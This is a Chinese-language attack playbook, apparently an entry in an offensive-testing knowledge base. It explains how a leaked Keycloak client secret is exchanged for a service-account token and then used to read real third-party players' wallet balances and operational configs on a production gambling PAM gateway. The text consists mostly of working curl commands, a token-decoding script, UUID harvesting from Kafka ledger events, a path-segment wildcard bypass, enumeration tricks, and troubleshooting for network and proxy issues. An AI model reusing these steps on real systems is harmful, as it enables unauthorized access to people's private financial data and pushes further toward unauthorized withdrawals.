# Keycloak 服务账号 client_secret 泄露 → client_credentials 令牌 → PAM 生产钱包跨用户读取

> 状态：**已实证到第三方真实玩家 live 余额**（finding 502）。此前版本仅用余额 0 的自注册测试号，"任意真实 UUID 可读"属推断，现已升级为实测。

## 0. 适用面 / 前置条件

- 目标有 Keycloak（常见 `keycloak.<env>.<brand>` 或 `api.<brand>-prod/keycloak`），realm 已知或可用 `/realms/<name>/.well-known/openid-configuration` 探测。
- 存在一个 **confidential client 且开了 service accounts**（client_credentials 可用），secret 从泄露面拿到：
  - 前端 dev server 任意文件读（Vite `/static/@fs/`、`?raw`、`?import&raw`）读到 `keys/prod/env`、`.env`；
  - git / CI / 容器 `/proc/self/environ` / Django DEBUG settings / 对象存储；
  - 关键变量名：`KEYCLOAK_CLIENT_ID`、`KEYCLOAK_CLIENT_SECRET`（也可能叫 `OIDC_CLIENT_SECRET`、`AUTH_CLIENT_SECRET`）。
  - 注意 dev 与 prod 可能复用同一 client secret —— dev `.env` 泄露即可打通生产。
- 下游 PAM/身份网关（`api.<brand>-pam-prod.<tld>`）信任该 realm 令牌，按 `X-Tenant-Id` 分租户。
- 目标玩家 UUID 获取途径（不需要登录）：
  - 生产账本 Kafka topic（如 `*-ledger.transaction-changed`）事件里的 `ownerId` 字段 —— 最可靠，且能拿到有真实流水的玩家；
  - 自注册账号 `profile.id` / `identity-management` 返回的 id；
  - 前端个人中心接口、公开排行榜/对局记录里的 user id。

## 1. 换令牌（核心一发）

```bash
KC=https://keycloak.el-central-prod.<brand>
curl -sS --noproxy '*' -X POST \
  "$KC/realms/<realm>/protocol/openid-connect/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=client_credentials' \
  --data-urlencode 'client_id=<CLIENT_ID>' \
  --data-urlencode 'client_secret=<REDACTED>'
```

期望：

```json
{"access_token":"eyJ...","expires_in":300,"token_type":"Bearer","scope":"email external profile"}
```

> 同一 client 不同泄露来源下 `expires_in` 见过 300 与 900，只认 `200 + access_token`。

解码 payload 看角色（决定后续能打多大面）：

```bash
python3 - <<'EOF'
import base64,json
t="<access_token>"
p=t.split('.')[1]; p+='='*(-len(p)%4)
print(json.dumps(json.loads(base64.urlsafe_b64decode(p)),indent=2,ensure_ascii=False))
EOF
```

本环境解出：

```
azp = middlelayer
preferred_username = service-account-middlelayer
max_access = tenant
aud = [<realm>, d-superset, account]
resource_access.<realm>.roles = ["conversion-rates","bo-admin"]
resource_access.d-superset.roles = ["Gamma"]
```

> 判据：`preferred_username` 形如 `service-account-<client_id>`，且 `resource_access` 出现后台角色 → 下游会把它当后台服务身份。
> `d-superset:Gamma` 是额外战果：同一 Bearer 可直接打 Superset（`superset.<env>.<brand>`）的 `/api/v1/dashboard/`、`/api/v1/database/`。

必做阴性对照：换随机 secret 应返回 `401 invalid_client`。只有 401/200 成对出现，才能排除"端点匿名放行"。

## 2. 打 PAM 网关读钱包（核心漏洞面）

需要 `Authorization: Bearer <token>`、`X-Tenant-Id: <tenant>`、目标玩家 UUID。

```bash
PAM=https://api.<brand>-pam-prod.<tld>
UID_=<玩家UUID>

curl -sS --noproxy '*' -D headers.txt \
  "$PAM/wallets/v1/user/$UID_/wallets" \
  -H "Authorization: Bearer $TOKEN" \
  -H "X-Tenant-Id: <tenant>"
```

期望回显：

```
HTTP/2 200
x-allowed-authn: true
x-allowed-authz: true

{"isNotFound":false,
 "wallets":{
   "<wallet-uuid>":{"type":"main","currencyCode":"USD","balanceAmount":"0.71",
                    "lastUpdatedOn":"2026-11-08T04:14:41.2243283Z"},
   ... 共 16 个币种 ...
 }}
```

若该玩家有流水，`aggregates` 还会给 `wagers.counter`、`deposits.amount`、`withdrawals.amount` —— 直接是资金面读数。

**关键补充：`owner_type` 段被网关通配。** 以下三者返回体完全一致（均 200），说明路径里该段未被校验，可任意填写放大测试面：

```bash
for ot in user users x; do
  curl -sS --noproxy '*' -o /dev/null -w "$ot %{http_code} %{size_download}\n" \
    "$PAM/wallets/v1/$ot/$UID_/wallets" \
    -H "Authorization: Bearer $TOKEN" -H "X-Tenant-Id: <tenant>"
done
# 实测：user / users / x → 200 7331（字节数一致）
```

同前缀的只读账户信息接口同样跨用户可读：

```bash
curl -sS --noproxy '*' "$PAM/wallets/v1/user/$UID_/currencies" \
  -H "Authorization: Bearer $TOKEN" -H "X-Tenant-Id: <tenant>"
# 200 ["BCH","BNB","BTC","CAD","DOGE","ETH","EUR","JPY","LTC","NZD","SOL","TRX","USD","USDC","USDT","XRP"]
```

同令牌可读的运营面（全部 GET 200）：

```bash
curl -sS --noproxy '*' "$PAM/identity-management/v1/segments"    -H "Authorization: Bearer $TOKEN" -H "X-Tenant-Id: <tenant>"
curl -sS --noproxy '*' "$PAM/bonuses/v1/bonus-templates"         -H "Authorization: Bearer $TOKEN" -H "X-Tenant-Id: <tenant>"
curl -sS --noproxy '*' "$PAM/casino/v1/game-configs"             -H "Authorization: Bearer $TOKEN" -H "X-Tenant-Id: <tenant>"
# game-configs 是分页大表：links.last = /casino/v1/game-configs?page%5Bnumber%5D=9154
# 即 9000+ 页运营配置可全量拉取（游戏上下架、RTP/限额等参数面）
```

## 3. 实证：跨用户读取第三方真实玩家（finding 502，2026-11-08）

不是测试号、不是推断，是生产真实玩家。三个 UUID 均取自生产账本 Kafka 事件的 `ownerId`：

| 玩家 UUID（掩码） | 返回 | 关键读数 |
|---|---|---|
| a3fb389f-****-****-****-************ | 200 7331B | USD 主钱包 `balanceAmount=0.71`，`lastUpdatedOn=2026-11-08T04:14:41Z`（当日更新，live） |
| 54e6cc76-****-****-****-************ | 200 7331B | 账本侧 USD 9.15 |
| 60ce5154-****-****-****-************ | 200 7331B | 账本侧 USD 7.97 |

三者的 `/currencies` 亦 200。**判据**：HTTP 200 + `isNotFound:false` + `wallets{}` 内有 `balanceAmount` 与当日 `lastUpdatedOn`，且这些 UUID 与攻击者服务账号无任何归属关系 → 跨用户金融数据泄露成立（IDOR / 缺失对象级授权）。

## 4. 必做阴性对照（区分"角色授权"与"网关整体放行"）

```bash
# a) 去掉租户头
curl -sS --noproxy '*' -D - "$PAM/wallets/v1/user/$UID_/wallets" \
  -H "Authorization: Bearer $TOKEN"
# 期望：HTTP/2 401 + forbidden + x-allowed-authn: false

# b) 租户名写错
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$PAM/wallets/v1/user/$UID_/wallets" \
  -H "Authorization: Bearer $TOKEN" -H "X-Tenant-Id: <错误品牌名>"
# 期望：401

# c) 不存在的路径前缀（证明没有"全放行"）
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$PAM/zzz/v1" \
  -H "Authorization: Bearer $TOKEN" -H "X-Tenant-Id: <tenant>"
# 期望：404 "404 page not found"（19 字节）

# d) 角色隔离：写/资金前缀
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$PAM/payments/v1" \
  -H "Authorization: Bearer $TOKEN" -H "X-Tenant-Id: <tenant>"
# 期望：403 + x-allowed-authz: false
```

实测边界（finding 502 复核）：`/payments/v1`、`/bonuses/v1` 其余子路由，以及 `/wallets/v1/*/` 下 `transactions`、`adjustments`、`credits`、`limits`、`payouts` 等 **19 个资源名一律 403**。没有可读的 credit/调账端点。

## 5. 影响面判定

- 按任意已知 UUID 遍历：真实币种钱包余额 + 投注/充值/提现聚合 → 资金面读取（横向、无归属校验）。
- `owner_type` 通配说明路由层不区分主体类型，后续版本若开放公司/系统账户路径，同一手法可扩面。
- `bo-admin` 角色意味着后台级读权限；若下游接受 `max_access=tenant`，换 tenant 头可横向到同平台其他品牌/租户。
- 能读奖金模板（流水倍率）、游戏运营配置 → 可还原活动/风控参数、限额口径。
- **是否可写：否。** 本次全 GET，写/资金前缀 403。不要据此宣称能改余额或发起出款；"打到出金"必须另找 payments/withdrawal 前缀的写权限或后台会话。
- 未知 UUID：`400 OWNER_WALLETS_NOT_INITIALIZED`（不是 404），可做"账号是否已开户"的轻量探测与存在性枚举。

## 6. 失败时的常见原因（本环境踩过的）

| 现象 | 原因 | 处理 |
|---|---|---|
| 连不上 / 超时 / 到了 198.18.x | 本机 mihomo TUN fake-ip 劫持域名 | `curl --interface <物理网卡IP> --resolve host:443:<真实IP>`；先 `dig @8.8.8.8 +short host` 取真实 IP |
| 5xx / 9 字节怪响应 | 系统代理污染 | `--noproxy '*'` 或 `requests trust_env=False` |
| 401 invalid_client | client_id/secret 不对，或未开 service accounts | 回泄露面核对变量名；试 `client_secret_post`/`client_secret_basic` 两种传法 |
| 401 forbidden + x-allowed-authn:false | 漏了 `X-Tenant-Id` | 补租户头，tenant 通常等于 realm 名或主品牌名 |
| 401 带租户头 | 租户名不对（大小写、品牌名 vs realm 名） | 两种都试；从前端 bundle grep `X-Tenant-Id` |
| 403 x-allowed-authz:false | 该服务账号无对应前缀角色 | 换有角色的路径（wallets/bonuses/casino 一类） |
| 403 出现在 wallets 子资源 | 该资源名不在授权列表 | 不是漏洞变化，回归 `/wallets` 与 `/currencies` 两个已授权项 |
| 400 OWNER_WALLETS_NOT_INITIALIZED | 该 UUID 没有钱包记录 | 换真实已开户玩家 UUID（从账本 ownerId 取） |
| 令牌突然失效 | `expires_in` 只有 300–900s | 重跑第 1 步（client_credentials 无 refresh 语义，直接重取） |

## 7. 与库内其他条目的关系

- 凭据来源：Vite dev server `/static/@fs/` 任意文件读（`vite-public-devserver-fs-raw-env-credential-leak`）；本任务为 dev `.env` 泄露。
- 同 Keycloak 另一条越权路：token-exchange `requested_subject` 用户模拟（`keycloak-token-exchange-requested-subject-impersonation`），不需要 client_secret，但需任意可登录账号。
- 自注册拿玩家 UUID：`pam-identity-register-unauth-keycloak-django-email-bind-sess`。
- 本条价值：**零账号**、只凭一个泄露 secret 拿服务账号身份，并实证读到第三方真实玩家 live 余额。

## 8. 复核记录（同一 client，不同泄露来源）

- task#56 / finding 497：secret 读自 prod env（Vite `@fs` 读 `/code/keys/prod/env`），`expires_in=900`，已实读到 12 币种生产钱包与 aggregates。
- task#61 / finding 498：在 **dev .env 泄露清单**拿到同一 `client_id=middlelayer` 的 secret，值与 prod 等价 → 服务凭据 dev/prod 共用。当时仅验证 Keycloak 发令牌；打 Keycloak 自身 `/admin/realms/<realm>/users` → 403、`/realms/<realm>/account` → 200。
- task#61 / finding 500：同 dev .env secret 的令牌直接打通下游 PAM，用自注册测试号（余额 0）读到 12 币种钱包；阴性对照齐备；但**未对第三方玩家取数**，判为推断。
- task#61 / finding 502（本条目升级依据）：用账本 Kafka 事件里的真实 `ownerId`，实测读到**第三方生产真实玩家**的 16 币种钱包与 live 余额（USD 0.71，当日 `lastUpdatedOn`），另两个真实 UUID 亦 200；新增 `owner_type` 通配（user/users/x 同响应）与 `/currencies` 跨用户可读；边界细化为 wallets 下 19 个资源名与 payments 全部 403。全程只读，无写操作。
- 结论：读面漏洞已闭合实证；**写/出金面仍未取得**，任何"能出金"的表述都不成立。
